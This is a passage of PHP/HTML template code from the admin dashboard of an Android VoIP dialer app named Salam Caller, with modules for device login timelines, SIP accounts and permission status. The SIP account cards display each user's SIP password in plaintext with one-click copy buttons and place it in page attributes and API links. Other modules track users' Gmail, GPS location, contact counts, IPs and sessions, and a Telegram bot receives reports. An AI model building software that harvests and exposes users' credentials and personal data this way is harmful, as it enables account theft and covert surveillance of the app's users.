                    <div class="launcher-title">Live Support Chat</div>
                    <div class="launcher-sub" id="hubLiveChatLabel"><?= $totalUnreadChat > 0 ? ($totalUnreadChat . ' unread messages') : 'Private 1-on-1 messenger' ?></div>
                </button>

                <button type="button" class="launcher-card" data-module="controls" data-search="maintenance lock app update version 4.0 apk download timer" onclick="selectModule('controls')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--amber);">
                        <?= icon_svg('wrench', 24) ?>
                        <?php if ($maintEnabled || $updEnabled): ?>
                            <span class="icon-notif-badge badge-amber pulse">ON</span>
                        <?php endif; ?>
                    </span>
                    <div class="launcher-title">Maintenance &amp; Update</div>
                    <div class="launcher-sub">Lock mode &amp; v<?= h($updName) ?> release</div>
                </button>

                <button type="button" class="launcher-card" data-module="notifications" data-search="admin message notification bell broadcast announcement preview" onclick="selectModule('notifications')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--blue);">
                        <?= icon_svg('bell', 24) ?>
                        <span class="icon-notif-badge badge-blue"><?= count($notifHistoryRows) ?></span>
                    </span>
                    <div class="launcher-title">Admin Message &amp; Bell</div>
                    <div class="launcher-sub">Broadcast notices &amp; preview</div>
                </button>

                <button type="button" class="launcher-card" data-module="features" data-search="feature controls tabs dialpad balance api recharge developer icons switchboard" onclick="selectModule('features')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--indigo);">
                        <?= icon_svg('sliders', 24) ?>
                        <span class="icon-notif-badge badge-indigo"><?= count($featureControls) ?></span>
                    </span>
                    <div class="launcher-title">All App Controls</div>
                    <div class="launcher-sub">Toggle tabs, tools &amp; APIs</div>
                </button>

                <button type="button" class="launcher-card" data-module="dynamic" data-search="dynamic ota app items add button portal over the air" onclick="selectModule('dynamic')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--emerald);">
                        <?= icon_svg('grid', 24) ?>
                        <span class="icon-notif-badge badge-green"><?= count($dynamicItemsList) ?></span>
                    </span>
                    <div class="launcher-title">Dynamic OTA Items</div>
                    <div class="launcher-sub">Push new tools without APK</div>
                </button>

                <button type="button" class="launcher-card" data-module="reports" data-search="telegram bot reports analytics calls contacts transfer recharge" onclick="selectModule('reports')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--cyan);">
                        <?= icon_svg('activity', 24) ?>
                        <span id="badgeBotReports" class="icon-notif-badge badge-cyan"><?= $tgCountTotal ?></span>
                    </span>
                    <div class="launcher-title">Bot Report Counters</div>
                    <div class="launcher-sub" id="hubReportsLabel"><?= $tgCountTotal ?> sent • Serial #<?= sprintf('%05d', $tgReportSerial) ?></div>
                </button>

                <button type="button" class="launcher-card" data-module="relay" data-search="telegram bot token chat id admin password security lock" onclick="selectModule('relay')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--tg);">
                        <?= icon_svg('send', 24) ?>
                        <span class="icon-notif-badge <?= $tgRelayConfigured ? 'badge-green' : '' ?>"><?= $tgRelayConfigured ? 'OK' : '!' ?></span>
                    </span>
                    <div class="launcher-title">Telegram &amp; Password</div>
                    <div class="launcher-sub">Bot token sync &amp; panel lock</div>
                </button>

                <button type="button" class="launcher-card <?= !$sipApiEnabled ? 'has-alert' : '' ?>" data-module="api_manager" data-search="sip api key limit quota lakh balance protection encrypt lock" onclick="selectModule('api_manager')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--cyan);">
                        <?= icon_svg('key', 24) ?>
                        <span class="icon-notif-badge <?= $sipApiEnabled ? 'badge-green' : 'pulse' ?>"><?= $sipApiEnabled ? (count($sipApiKeysList) > 0 ? count($sipApiKeysList) : 'ON') : 'OFF' ?></span>
                    </span>
                    <div class="launcher-title">Balance API &amp; Keys</div>
                    <div class="launcher-sub"><?= $sipApiEnabled ? ($sipApiRequireKey ? 'Key Lock ON' : 'Live Synced') : 'API Paused' ?> • <?= count($sipApiKeysList) ?> Keys</div>
                </button>

                <button type="button" class="launcher-card <?= !empty($ringtoneControls['maintenance_mode']) ? 'has-alert' : '' ?>" data-module="sound_manager" data-search="notification ringtone sound music audio preset maintenance lock" onclick="selectModule('sound_manager')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--amber);">
                        <?= icon_svg('music', 24) ?>
                        <span class="icon-notif-badge <?= !empty($ringtoneControls['maintenance_mode']) ? 'pulse' : 'badge-amber' ?>"><?= !empty($ringtoneControls['maintenance_mode']) ? 'MAINT' : count($soundPresetsList) ?></span>
                    </span>
                    <div class="launcher-title">Ringtones &amp; Sounds</div>
                    <div class="launcher-sub"><?= count($soundPresetsList) ?> Presets • Add, Edit &amp; Maint</div>
                </button>

                <button type="button" class="launcher-card" data-module="transactions" data-search="balance transfer recharge history credit voucher statement bdt" onclick="selectModule('transactions')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--emerald);">
                        <?= icon_svg('wallet', 24) ?>
                        <span class="icon-notif-badge badge-green"><?= count($balanceTxRows) ?></span>
                    </span>
                    <div class="launcher-title">Transfers &amp; Recharge</div>
                    <div class="launcher-sub"><?= count($balanceTxRows) ?> Records • Synced to App</div>
                </button>

                <button type="button" class="launcher-card" data-module="tariffs" data-search="call tariff rate per minute sip provider prefix country billing" onclick="selectModule('tariffs')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--indigo);">
                        <?= icon_svg('globe', 24) ?>
                        <span class="icon-notif-badge badge-indigo"><?= count($callTariffsList) ?></span>
                    </span>
                    <div class="launcher-title">Call Tariff &amp; Rates</div>
                    <div class="launcher-sub"><?= count($callTariffsList) ?> Prefixes • Per-Provider</div>
                </button>

                <button type="button" class="launcher-card" data-module="developer" data-search="developer about abdus salam contact mail facebook telegram" onclick="selectModule('developer')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--cobalt);">
                        <?= icon_svg('user', 24) ?>
                    </span>
                    <div class="launcher-title">Developer &amp; About</div>
                    <div class="launcher-sub">Abdus Salam • Contact grid</div>
                </button>
            </div>
        </section>

        <!-- MODULE: Daily Devices, New Installs & Date-Wise Login Timeline -->
        <section id="daily" class="module-sec hidden" data-sec="daily" data-title="Daily Devices &amp; Date-Wise Login Activity">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('calendar', 16) ?></span>
                    <span>Daily Devices &amp; Date-Wise Login Timeline</span>
                    <span id="dailyNewBadgePill" class="pill <?= $newDevicesCount > 0 ? 'pill-red' : 'pill-blue' ?>">
                        <?= $newDevicesCount > 0 ? ($newDevicesCount . ' Unseen New') : ($todayActiveDevicesCount . ' Active Today') ?>
                    </span>
                </h2>
                <div style="display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
                    <?php if ($newDevicesCount > 0): ?>
                        <button type="button" id="markSeenBtn" class="btn btn-green btn-sm" onclick="markNewDevicesSeen(this)">
                            <?= icon_svg('check', 14) ?> Mark <?= $newDevicesCount ?> New Seen
                        </button>
                    <?php endif; ?>
                </div>
            </div>
            <div class="bn-note">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>দৈনিক ডিভাইস ও লগইন টাইমলাইন:</strong> এখানে প্রতিদিনের নতুন অ্যাপ ইনস্টল ও অ্যাক্টিভ ইউজারদের তালিকা তারিখ অনুযায়ী দেখা যায়। <b>Today / Yesterday / New Installs</b> বাটন দিয়ে দ্রুত ফিল্টার করুন এবং নতুন ডিভাইস দেখা হয়ে গেলে <b>Mark New Seen</b> চাপুন।</div>
            </div>

            <div class="card" style="margin-bottom:14px; padding:14px;">
                <div class="filter-bar">
                    <input type="text" id="dailySearchInput" placeholder="Search by device, serial, SIP user, domain or IP..." oninput="filterDailyCards()">
                    <input type="date" id="dailyDatePicker" value="" onchange="onDailyDatePickerChange()" style="max-width:190px;" title="Filter by specific date">
                    <div class="seg-group">
                        <button type="button" class="seg-btn active" onclick="setDailyDatePreset('all', this)">All Dates</button>
                        <button type="button" class="seg-btn" onclick="setDailyDatePreset('<?= h($todayDateStr) ?>', this)">Today</button>
                        <button type="button" class="seg-btn" onclick="setDailyDatePreset('<?= h($yesterdayDateStr) ?>', this)">Yesterday</button>
                        <button type="button" class="seg-btn" onclick="setDailyDatePreset('new_only', this)">New Installs</button>
                    </div>
                </div>
            </div>

            <?php if (empty($dailyActivityRows)): ?>
                <div class="card" style="text-align:center; padding:32px; color:var(--muted);">
                    No daily device login activity recorded yet. Open Salam Caller on any phone to start live date-wise tracking.
                </div>
            <?php else:
                $groupedDaily = [];
                foreach ($dailyActivityRows as $dar) {
                    $dtKey = (string)($dar['activity_date'] ?: $todayDateStr);
                    $groupedDaily[$dtKey][] = $dar;
                }
                krsort($groupedDaily);
            ?>
                <div id="dailyTimelineContainer">
                    <?php foreach ($groupedDaily as $dateKey => $itemsOnDate):
                        $dateHuman = ($dateKey === $todayDateStr)
                            ? ('Today • ' . date('d M Y', strtotime($dateKey)))
                            : (($dateKey === $yesterdayDateStr)
                                ? ('Yesterday • ' . date('d M Y', strtotime($dateKey)))
                                : date('l, d M Y', strtotime($dateKey)));
                    ?>
                        <div class="daily-date-group" data-group-date="<?= h($dateKey) ?>">
                            <div class="date-group-hdr">
                                <span style="display:flex; align-items:center; gap:7px;">
                                    <?= icon_svg('calendar', 15) ?> <?= h($dateHuman) ?>
                                </span>
                                <span class="pill pill-blue"><?= count($itemsOnDate) ?> Devices</span>
                            </div>
                            <div class="daily-card-grid">
                                <?php foreach ($itemsOnDate as $dar):
                                    $did = (string)$dar['device_id'];
                                    $dSer = (int)($dar['device_serial'] ?? 0);
                                    $instTs = (int)($dar['installed_at'] ?? 0);
                                    $isNewOnDate = ($instTs > 0 && date('Y-m-d', $instTs) === $dateKey);
                                    $isUnseenNew = ($dSer > $adminSeenSerial);
                                    $isOnNow = ((int)($dar['is_online'] ?? 0) === 1) && ((int)($dar['last_seen_at'] ?? 0) >= $cutoff);
                                    $dModel = (string)($dar['device_model'] ?: 'Android Device');
                                    $dSip = (string)($dar['sip_username'] ?: 'No SIP');
                                    $dDisp = (string)($dar['sip_display_name'] ?: '');
                                    $dIp = (string)($dar['ip_address'] ?: '—');
                                    $dSess = $devicesInspectorData[$did] ?? compute_device_session_stats($dar, $now, $cutoff);
                                    $searchStr = strtolower("#{$dSer} {$dModel} {$did} {$dSip} {$dDisp} {$dIp} {$dateKey} " . (string)($dSess['device_timezone'] ?? ''));
                                ?>
                                    <div class="card daily-item-card"
                                         data-date="<?= h($dateKey) ?>"
                                         data-is-new="<?= $isNewOnDate ? '1' : '0' ?>"
                                         data-search="<?= h($searchStr) ?>"
                                         style="display:flex; flex-direction:column; gap:10px; <?= $isUnseenNew ? 'border:2px solid rgba(217,48,37,0.45);' : '' ?>">
                                        <div class="card-head" style="margin-bottom:0;">
                                            <div class="card-title-wrap">
                                                <span class="icon-badge" style="--c: <?= $isOnNow ? 'var(--emerald)' : 'var(--blue)' ?>;">
                                                    <?= icon_svg('devices', 19) ?>
                                                </span>
                                                <div style="min-width:0;">
                                                    <h2 style="font-size:15px;">#<?= $dSer ?> • <?= h($dModel) ?></h2>
                                                    <small>v<?= h((string)($dar['app_version'] ?: '4.0')) ?> • IP: <?= h($dIp) ?></small>
                                                </div>
                                            </div>
                                            <div style="display:flex; gap:5px; flex-wrap:wrap; justify-content:flex-end;">
                                                <?php if ($isUnseenNew): ?><span class="pill pill-red">NEW</span><?php endif; ?>
                                                <?php if ($isNewOnDate): ?><span class="pill pill-indigo">New Install</span><?php endif; ?>
                                                <span class="pill <?= $isOnNow ? 'pill-green' : 'pill-gray' ?>"><?= $isOnNow ? 'Online' : 'Offline' ?></span>
                                            </div>
                                        </div>

                                        <div class="info-tile-grid">
                                            <div class="info-tile">
                                                <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('clock', 14) ?></span>
                                                <div style="min-width:0;">
                                                    <div class="info-lbl">BD Time (Last Seen)</div>
                                                    <div class="info-val"><?= h(format_bd_time((int)$dar['last_seen_at'], 'h:i:s A')) ?></div>
                                                </div>
                                            </div>
                                            <div class="info-tile">
                                                <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('activity', 14) ?></span>
                                                <div style="min-width:0;">
                                                    <div class="info-lbl"><?= $isOnNow ? 'Live Session Used' : 'Last Offline (BD)' ?></div>
                                                    <?php if ($isOnNow): ?>
                                                        <div class="info-val" style="color:var(--emerald);" data-live-duration="<?= (int)$dSess['session_started_at'] ?>"><?= h((string)$dSess['current_session_human']) ?></div>
                                                    <?php else: ?>
                                                        <div class="info-val"><?= h((string)$dSess['bd_last_offline_human']) ?></div>
                                                    <?php endif; ?>
                                                </div>
                                            </div>
                                            <div class="info-tile">
                                                <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('globe', 14) ?></span>
                                                <div style="min-width:0;">
                                                    <div class="info-lbl">SIP Account</div>
                                                    <div class="info-val mono" title="<?= h($dSip) ?>"><?= h($dSip) ?></div>
                                                </div>
                                            </div>
                                            <div class="info-tile">
                                                <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('refresh', 14) ?></span>
                                                <div style="min-width:0;">
                                                    <div class="info-lbl">Total Online / Logins</div>
                                                    <div class="info-val"><?= h((string)$dSess['total_online_human']) ?> • <?= max(1, (int)($dar['login_count'] ?? 1)) ?>x</div>
                                                </div>
                                            </div>
                                            <div class="info-tile info-tile-full">
                                                <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('globe', 14) ?></span>
                                                <div style="min-width:0;">
                                                    <div class="info-lbl">Auto Timezone &amp; Country Local Time</div>
                                                    <div class="info-val" data-live-tz="<?= h((string)$dSess['device_timezone']) ?>"><?= h((string)$dSess['device_timezone']) ?> (<?= h((string)$dSess['device_tz_offset_label']) ?>) • <?= h((string)$dSess['device_local_now_human']) ?></div>
                                                </div>
                                            </div>
                                            <?php if ($instTs > 0): ?>
                                                <div class="info-tile info-tile-full">
                                                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('calendar', 14) ?></span>
                                                    <div style="min-width:0;">
                                                        <div class="info-lbl">App Installed On (BD Time)</div>
                                                        <div class="info-val"><?= h(format_bd_time($instTs)) ?></div>
                                                    </div>
                                                </div>
                                            <?php endif; ?>
                                        </div>

                                        <div style="display:flex; gap:8px; margin-top:auto;">
                                            <button type="button" class="btn btn-sm" style="flex:1;" onclick="openDeviceInspector(<?= h((string)json_encode($did)) ?>)">
                                                <?= icon_svg('eye', 14) ?> Full Card &amp; SIP
                                            </button>
                                            <button type="button" class="btn btn-soft btn-sm" onclick="openLiveChatWithDevice(<?= h((string)json_encode($did)) ?>)">
                                                <?= icon_svg('message', 14) ?> Chat
                                            </button>
                                        </div>
                                    </div>
                                <?php endforeach; ?>
                            </div>
                        </div>
                    <?php endforeach; ?>
                </div>
            <?php endif; ?>
        </section>

        <!-- MODULE: SIP Account Logins Card View (Domain, Username, Password, Port, Display Name) -->
        <section id="sip_accounts" class="module-sec hidden" data-sec="sip_accounts" data-title="SIP Account Logins (Full Card View)">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('key', 16) ?></span>
                    <span>SIP Account Logins Card View</span>
                    <span class="pill pill-cyan"><?= count($sipAccountCards) ?> Accounts</span>
                </h2>
            </div>
            <div class="bn-note bn-cyan">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>SIP অ্যাকাউন্ট লগইন কার্ড:</strong> ইউজাররা অ্যাপের ভেতরে যেসব SIP অ্যাকাউন্ট (ইউজারনেম, সার্ভার ডোমেইন, পোর্ট ও ব্যালেন্স) যুক্ত করেছে তা এখানে সুন্দর কার্ড আকারে দেখতে পারবেন। <b>Free SIP P2P মেসেজ</b> শুধু এই তালিকাভুক্ত Salam Caller অ্যাপ ইউজারদের মধ্যেই কাজ করে।</div>
            </div>

            <?php
                $sipActCnt = 0;
                $sipOnCnt = 0;
                foreach ($sipAccountCards as $scTmp) {
                    if (!empty($scTmp['is_active'])) $sipActCnt++;
                    if (!empty($scTmp['is_online'])) $sipOnCnt++;
                }
            ?>
            <div class="card" style="margin-bottom:14px; padding:14px;">
                <div class="filter-bar">
                    <input type="text" id="sipCardsSearch" placeholder="Search display name, username, domain, port or device..." oninput="filterSipCards()">
                    <div class="seg-group">
                        <button type="button" class="seg-btn active" onclick="setSipFilter('all', this)">All (<?= count($sipAccountCards) ?>)</button>
                        <button type="button" class="seg-btn" onclick="setSipFilter('active', this)">Active Only (<?= $sipActCnt ?>)</button>
                        <button type="button" class="seg-btn" onclick="setSipFilter('online', this)">Online Devices (<?= $sipOnCnt ?>)</button>
                    </div>
                </div>
            </div>

            <?php if (empty($sipAccountCards)): ?>
                <div class="card" style="text-align:center; padding:32px; color:var(--muted);">
                    No SIP accounts logged in yet. When a user logs into any SIP account, full credentials (Domain, Username, Password, Port, Display Name) appear here automatically.
                </div>
            <?php else: ?>
                <div class="sip-card-grid" id="sipCardsContainer">
                    <?php foreach ($sipAccountCards as $idx => $sc):
                        $sipUri = ($sc['username'] !== '' && $sc['domain'] !== '')
                            ? ('sip:' . $sc['username'] . '@' . $sc['domain'] . ':' . $sc['port'])
                            : '';
                        $balTestUrl = ($sc['username'] !== '' && $sc['domain'] !== '')
                            ? str_replace(
                                ['{domain}', '{user}', '{port}', '{pass}'],
                                [rawurlencode($sc['domain']), rawurlencode($sc['username']), rawurlencode((string)$sc['port']), rawurlencode($sc['password'])],
                                $balanceApiTemplate
                            )
                            : '';
                        $scSearch = strtolower($sc['display_name'] . ' ' . $sc['username'] . ' ' . $sc['domain'] . ' ' . $sc['port'] . ' ' . $sc['device_model'] . ' ' . $sc['device_serial']);
                        $passDomId = 'sipCardPass_' . $idx;
                    ?>
                        <div class="card sip-login-card"
                             data-active="<?= $sc['is_active'] ? '1' : '0' ?>"
                             data-online="<?= $sc['is_online'] ? '1' : '0' ?>"
                             data-search="<?= h($scSearch) ?>"
                             style="display:flex; flex-direction:column; gap:12px;">
                            <div class="card-head" style="margin-bottom:0;">
                                <div class="card-title-wrap">
                                    <span class="icon-badge" style="--c: <?= $sc['is_active'] ? 'var(--cyan)' : 'var(--blue)' ?>;">
                                        <?= icon_svg('globe', 20) ?>
                                    </span>
                                    <div style="min-width:0;">
                                        <h2><?= h($sc['display_name'] !== '' ? $sc['display_name'] : $sc['username']) ?></h2>
                                        <small>#<?= (int)$sc['device_serial'] ?> • <?= h($sc['device_model']) ?></small>
                                    </div>
                                </div>
                                <div style="display:flex; gap:5px; flex-wrap:wrap; justify-content:flex-end;">
                                    <?php if ($sc['is_active']): ?><span class="pill pill-green">Active SIP</span><?php endif; ?>
                                    <span class="pill <?= $sc['is_online'] ? 'pill-blue' : 'pill-gray' ?>"><?= $sc['is_online'] ? 'Online' : 'Offline' ?></span>
                                </div>
                            </div>

                            <div class="info-tile-grid">
                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--indigo);"><?= icon_svg('user', 14) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Display Name</div>
                                        <div class="info-val"><?= h($sc['display_name'] !== '' ? $sc['display_name'] : 'Not set') ?></div>
                                    </div>
                                    <?php if ($sc['display_name'] !== ''): ?>
                                        <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(<?= h((string)json_encode($sc['display_name'])) ?>, 'Display Name', this)"><?= icon_svg('copy', 12) ?></button>
                                    <?php endif; ?>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('globe', 14) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">SIP Domain / Server</div>
                                        <div class="info-val mono"><?= h($sc['domain']) ?></div>
                                    </div>
                                    <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(<?= h((string)json_encode($sc['domain'])) ?>, 'SIP Domain', this)"><?= icon_svg('copy', 12) ?></button>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('shield', 14) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">SIP Username</div>
                                        <div class="info-val mono"><?= h($sc['username']) ?></div>
                                    </div>
                                    <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(<?= h((string)json_encode($sc['username'])) ?>, 'SIP Username', this)"><?= icon_svg('copy', 12) ?></button>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('lock', 14) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">SIP Password</div>
                                        <div id="<?= h($passDomId) ?>" class="info-val mono" style="color:var(--crimson);" data-real-pass="<?= h($sc['password']) ?>">
                                            <?= h($sc['password'] !== '' ? $sc['password'] : 'Not saved') ?>
                                        </div>
                                    </div>
                                    <?php if ($sc['password'] !== ''): ?>
                                        <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(<?= h((string)json_encode($sc['password'])) ?>, 'SIP Password', this)"><?= icon_svg('copy', 12) ?></button>
                                    <?php endif; ?>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--amber);"><?= icon_svg('sliders', 14) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Port &amp; Transport</div>
                                        <div class="info-val mono"><?= (int)$sc['port'] ?> • <?= h($sc['transport']) ?></div>
                                    </div>
                                    <button type="button" class="btn btn-soft btn-sm" onclick="copyValueWithToast(<?= h((string)json_encode((string)$sc['port'])) ?>, 'SIP Port', this)"><?= icon_svg('copy', 12) ?></button>
                                </div>

                                <div class="info-tile">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('wallet', 14) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">SIP Balance</div>
                                        <div class="info-val" style="color:var(--emerald);"><?= h($sc['balance']) ?></div>
                                    </div>
                                </div>

                                <div class="info-tile info-tile-full">
                                    <span class="icon-badge icon-badge-sm" style="--c: var(--cobalt);"><?= icon_svg('clock', 14) ?></span>
                                    <div style="min-width:0; flex:1;">
                                        <div class="info-lbl">Logged In / Updated • IP Address</div>
                                        <div class="info-val"><?= h($sc['updated_human']) ?> • IP <?= h($sc['ip_address']) ?></div>
                                    </div>
                                </div>
                            </div>

                            <div style="display:flex; flex-wrap:wrap; gap:7px; margin-top:auto;">
                                <?php if ($sipUri !== ''): ?>
                                    <button type="button" class="btn btn-sm" style="flex:1;" onclick="copyValueWithToast(<?= h((string)json_encode("Display Name: {$sc['display_name']}\nDomain: {$sc['domain']}\nUsername: {$sc['username']}\nPassword: {$sc['password']}\nPort: {$sc['port']} ({$sc['transport']})")) ?>, 'All SIP Credentials', this)">
                                        <?= icon_svg('copy', 13) ?> Copy Full Credentials
                                    </button>
                                <?php endif; ?>
                                <?php if ($balTestUrl !== ''): ?>
                                    <a href="<?= h($balTestUrl) ?>" target="_blank" rel="noopener" class="btn btn-outline btn-sm">
                                        <?= icon_svg('wallet', 13) ?> API Balance
                                    </a>
                                <?php endif; ?>
                                <button type="button" class="btn btn-soft btn-sm" onclick="openDeviceInspector(<?= h((string)json_encode($sc['device_id'])) ?>)">
                                    <?= icon_svg('eye', 13) ?> Device
                                </button>
                            </div>
                        </div>
                    <?php endforeach; ?>
                </div>
            <?php endif; ?>
        </section>

        <!-- MODULE: New App Permissions & Device Readiness -->
        <section id="permissions" class="module-sec hidden" data-sec="permissions" data-title="New App Permissions &amp; Setup Readiness">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('shield', 16) ?></span>
                    <span>New Apps Permission &amp; Setup Status</span>
                    <span class="pill pill-green"><?= $totalDevices ?> Devices</span>
                </h2>
            </div>
            <div class="bn-note bn-emerald">
                <span class="bn-note-badge">বাংলা বিবরণ</span>
                <div><strong>অ্যাপ পারমিশন ও সেটআপ স্ট্যাটাস:</strong> কোনো ইউজারের কল, সাউন্ড বা নোটিফিকেশন না আসলে এখানে দেখুন তার ফোনে <b>Notification, Microphone, Phone, Contacts</b> ও <b>Battery Unrestricted</b> পারমিশন চালু আছে কি না।</div>
            </div>

            <div class="card" style="margin-bottom:14px; padding:14px;">
                <div class="filter-bar">
                    <input type="text" id="permSearchInput" placeholder="Search device, SIP, Gmail or location..." oninput="filterPermCards()">
                    <div class="seg-group">
                        <button type="button" class="seg-btn active" onclick="setPermFilter('all', this)">All Devices</button>
                        <button type="button" class="seg-btn" onclick="setPermFilter('new', this)">New Today</button>
                        <button type="button" class="seg-btn" onclick="setPermFilter('full', this)">4+ Granted</button>
                    </div>
                </div>
            </div>

            <?php if (empty($devices)): ?>
                <div class="card" style="text-align:center; padding:32px; color:var(--muted);">
                    No devices registered yet.
                </div>
            <?php else: ?>
                <div class="devices-grid" id="permCardsContainer">
                    <?php foreach ($devices as $d):
                        $did = (string)$d['device_id'];
                        $flags = build_device_permissions_flags($d);
                        $grantedCount = count(array_filter($flags));
                        $instTs = (int)($d['installed_at'] ?? 0);
                        $isNewToday = ($instTs >= $todayStartTs);
                        $isOnNow = ((int)$d['is_online'] === 1) && ((int)$d['last_seen_at'] >= $cutoff);
                        $permSearch = strtolower('#' . $d['device_serial'] . ' ' . $d['device_model'] . ' ' . $d['sip_username'] . ' ' . $d['gmail'] . ' ' . $d['location_text']);
                    ?>
                        <div class="card perm-device-card"
                             data-is-new="<?= $isNewToday ? '1' : '0' ?>"
                             data-granted="<?= $grantedCount ?>"
                             data-search="<?= h($permSearch) ?>"
                             style="display:flex; flex-direction:column; gap:12px;">
                            <div class="card-head" style="margin-bottom:0;">
                                <div class="card-title-wrap">
                                    <span class="icon-badge" style="--c: <?= $grantedCount >= 4 ? 'var(--emerald)' : 'var(--amber)' ?>;">
                                        <?= icon_svg('shield', 20) ?>
                                    </span>
                                    <div style="min-width:0;">
                                        <h2>#<?= (int)$d['device_serial'] ?> • <?= h((string)$d['device_model'] ?: 'Android Device') ?></h2>
                                        <small>Installed: <?= $instTs > 0 ? date('d M Y, h:i A', $instTs) : '—' ?></small>
                                    </div>
                                </div>
                                <div style="display:flex; gap:5px; flex-wrap:wrap;">
                                    <?php if ($isNewToday): ?><span class="pill pill-red">New Today</span><?php endif; ?>
                                    <span class="pill <?= $grantedCount >= 4 ? 'pill-green' : 'pill-amber' ?>"><?= $grantedCount ?>/6 Active</span>
                                </div>
                            </div>

                            <div class="perm-grid">
                                <div class="perm-chip <?= $flags['network'] ? 'granted' : 'pending' ?>">
                                    <?= icon_svg($flags['network'] ? 'check' : 'wifi', 13) ?>
                                    <span>Network / WiFi</span>
                                </div>
                                <div class="perm-chip <?= $flags['contacts'] ? 'granted' : 'pending' ?>">
                                    <?= icon_svg($flags['contacts'] ? 'check' : 'contacts', 13) ?>
                                    <span>Contacts (<?= (int)($d['contacts_count'] ?? 0) ?>)</span>
                                </div>
                                <div class="perm-chip <?= $flags['gps'] ? 'granted' : 'pending' ?>">
                                    <?= icon_svg($flags['gps'] ? 'check' : 'pin', 13) ?>
                                    <span>Location / GPS</span>
                                </div>
                                <div class="perm-chip <?= $flags['gmail'] ? 'granted' : 'pending' ?>">
                                    <?= icon_svg($flags['gmail'] ? 'check' : 'mail', 13) ?>
                                    <span>Google / Gmail</span>
                                </div>
                                <div class="perm-chip <?= $flags['sip'] ? 'granted' : 'pending' ?>">
                                    <?= icon_svg($flags['sip'] ? 'check' : 'globe', 13) ?>
                                    <span>SIP Login</span>
                                </div>
                                <div class="perm-chip <?= $flags['calls'] ? 'granted' : 'pending' ?>">
                                    <?= icon_svg($flags['calls'] ? 'check' : 'phone', 13) ?>
                                    <span>Call / Audio</span>
                                </div>
                            </div>

                            <div style="font-size:11.5px; color:var(--muted); display:flex; justify-content:space-between; gap:8px; flex-wrap:wrap;">
                                <span>Last Sync: <strong><?= date('d M, h:i:s A', (int)$d['last_seen_at']) ?></strong></span>
                                <span class="pill <?= $isOnNow ? 'pill-green' : 'pill-gray' ?>" style="padding:2px 8px; font-size:10.5px;"><?= $isOnNow ? 'Online' : 'Offline' ?></span>
                            </div>

                            <div style="display:flex; gap:8px; margin-top:auto;">
                                <button type="button" class="btn btn-sm" style="flex:1;" onclick="openDeviceInspector(<?= h((string)json_encode($did)) ?>)">
                                    <?= icon_svg('eye', 14) ?> Inspect Telemetry
                                </button>
                                <button type="button" class="btn btn-soft btn-sm" onclick="openLiveChatWithDevice(<?= h((string)json_encode($did)) ?>)">
                                    <?= icon_svg('message', 14) ?> Chat
                                </button>
                            </div>
                        </div>
                    <?php endforeach; ?>
                </div>
            <?php endif; ?>
        </section>

        <!-- Devices Monitor Grid View -->
        <section id="devices" class="module-sec hidden" data-sec="devices" data-title="Live Devices Monitor Grid">
            <div class="sec-bar">
                <h2 class="sec-title">
                    <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('devices', 16) ?></span>
                    <span>Live Devices Monitor Grid</span>
                    <span class="pill pill-green"><?= $onlineDevices ?> Online</span>
                    <?php if ($hiddenDuplicatesCount > 0): ?>
                        <span class="pill pill-amber"><?= $hiddenDuplicatesCount ?> exact duplicates hidden</span>
                    <?php endif; ?>
                </h2>
                <div style="display:flex; flex-wrap:wrap; gap:8px; align-items:center;">
                    <?php if ($hiddenDuplicatesCount > 0): ?>
                        <form method="post" style="margin:0;" onsubmit="return confirm('Permanently merge and remove <?= $hiddenDuplicatesCount ?> 100% exact duplicate device records?');">
                            <input type="hidden" name="csrf_token" value="<?= h($token) ?>">
                            <input type="hidden" name="act" value="clean_duplicate_devices">
